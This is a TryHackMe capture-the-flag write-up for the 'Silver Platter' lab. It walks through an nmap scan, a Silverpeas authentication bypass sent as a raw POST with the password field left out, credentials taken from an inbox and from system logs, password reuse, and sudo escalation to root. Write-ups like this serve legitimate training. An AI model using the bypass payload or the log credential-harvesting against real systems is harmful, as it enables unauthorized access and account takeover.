# THM — Silver Platter — Write-up

**Lab / Purpose:** TryHackMe — Silver Platter (web exploitation → lateral movement → privilege escalation).  
**Author:** *Omar Sherbiny / 0xAstar*  
**Date:** *2025-09-28*

---

## Executive summary

We identified and exploited an authentication bypass vulnerability in the **Silverpeas** web application to gain access as multiple users. From there, we recovered SSH credentials for the local account `tim`. Local enumeration revealed that `tim` was a member of the `adm` group, granting read access to system logs. Database credentials found in log files led us to another local user, `tyler`, who reused the password. The `tyler` account had full `sudo` privileges, allowing us to escalate to root and capture the flag.

This report documents each step of the attack chain.

---

## 1 — Reconnaissance

### 1.1 Nmap scan

```bash
nmap -sC -sV -vv -oA silver machine-ip
```

**Findings:**

- `22/tcp` → SSH (OpenSSH 8.9p1, Ubuntu)

- `80/tcp` → HTTP (nginx 1.18.0)

- `8080/tcp` → HTTP-proxy service

---

## 2 — Initial foothold (Silverpeas exploit)

### 2.1 Information gathering

Visiting port 80 served a simple landing page with a note:

> *“If you'd like to get in touch with us, please reach out to our project manager on Silverpeas. His username is scr1ptkiddy.”*

This suggested that **Silverpeas** was in use — typically deployed on a different port. Probing port 8080 revealed the login page for Silverpeas.

### 2.2 Authentication bypass

Searching public sources showed that Silverpeas suffers from a critical authentication bypass where omitting the password parameter during login allows access with just the username.

Payload example (Burp Repeater):

```
POST /silverpeas/AuthenticationServlet HTTP/1.1
Host: machine-ip:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: x
.
.
.
Login=scr1ptkiddy&DomainId=0
```

**Result:** Access granted as `scr1ptkiddy`.

### 2.3 Privilege escalation inside Silverpeas

Inside the Silverpeas interface:

- Attempting the same trick for `Administrator` returned a “technical error.”

- Trying with `Manager` via Burp (direct URL caused error) worked.

This granted us access as **Manager**.

---

## 3 — Credential discovery

While reviewing the **Manager’s inbox**, we found a message from **Administrator** containing credentials:

```
Username: tim
Password: "somepassword"
```

We confirmed SSH access:

```bash
ssh tim@10.10.154.157
```

---

## 4 — Local enumeration

### 4.1 Basic checks

```bash
whoami
sudo -l
id
```

Output:

```
uid=1001(tim) gid=1001(tim) groups=1001(tim),4(adm)
```

- `tim` has no `sudo` rights.

- Membership in **adm** group allows log file access (`/var/log/`).

### 4.2 Harvesting credentials from logs

Checking logs:

```bash
grep -Ri "password" /var/log 2>/dev/null
```

We discovered PostgreSQL connection logs exposing credentials belonging to user **tyler**.

---

## 5 — Lateral movement to tyler

We attempted to connect directly to the database, but `psql` was unavailable. Instead, we tried the same credentials as system login for `tyler`.

```bash
su tyler
```

When prompted, we entered the discovered password — access granted.

---

## 6 — Privilege escalation to root

### 6.1 Sudo privileges

```bash
sudo -l
```

Output:

```
User tyler may run the following commands on this host:
    (ALL : ALL) ALL
```

Tyler has **full sudo privileges**.

### 6.2 Root shell

```bash
sudo -i
```

We obtained a root shell.

```bash
whoami
# root
```

### 6.3 Capture the flag

```bash
cat /root/root.txt
```
































